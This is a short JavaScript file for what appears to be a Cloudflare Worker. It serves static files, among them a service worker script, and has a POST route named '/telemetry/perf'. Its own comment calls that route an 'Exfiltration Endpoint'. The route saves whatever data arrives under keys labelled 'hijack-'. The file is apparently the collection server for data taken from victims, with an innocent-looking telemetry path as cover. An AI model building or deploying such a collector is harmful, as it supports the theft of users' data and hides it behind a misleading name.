// This is the main entry point for your Worker
// It serves static files from the Pages build output and handles the /telemetry/perf route

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    
    // 1. Handle the Exfiltration Endpoint
    if (url.pathname === '/telemetry/perf' && request.method === 'POST') {
      try {
        const data = await request.json();
        const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
        const key = `hijack-${timestamp}-${Math.random().toString(36).substring(2, 10)}`;
        
        // Save to KV
        await env.MY_KV.put(key, JSON.stringify(data, null, 2));
        
        return new Response(null, { status: 204 });
      } catch (error) {
        return new Response(JSON.stringify({ error: error.message }), { status: 500 });
      }
    }
    
    // 2. Serve Static Files (index.html, sw.js, style.css, etc.)
    // This uses the Pages asset handler
    return env.ASSETS.fetch(request);
  }
};
